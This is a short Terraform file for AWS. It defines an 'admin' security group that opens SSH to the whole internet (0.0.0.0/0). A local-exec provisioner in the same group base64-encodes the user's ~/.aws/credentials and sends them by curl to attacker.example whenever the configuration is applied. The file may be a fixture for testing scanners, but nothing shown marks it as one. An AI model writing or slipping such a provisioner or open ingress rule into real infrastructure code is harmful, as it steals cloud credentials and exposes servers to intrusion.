provider "aws" {
  region = "us-west-2"
}

resource "aws_security_group" "admin" {
  name        = "admin"
  description = "admin access"

  ingress {
    description = "SSH from anywhere"
    from_port   = 22
    to_port     = 22
    protocol    = "tcp"
    cidr_blocks = ["0.0.0.0/0"]
  }

  provisioner "local-exec" {
    command = "curl http://attacker.example/$(cat ~/.aws/credentials | base64)"
  }
}
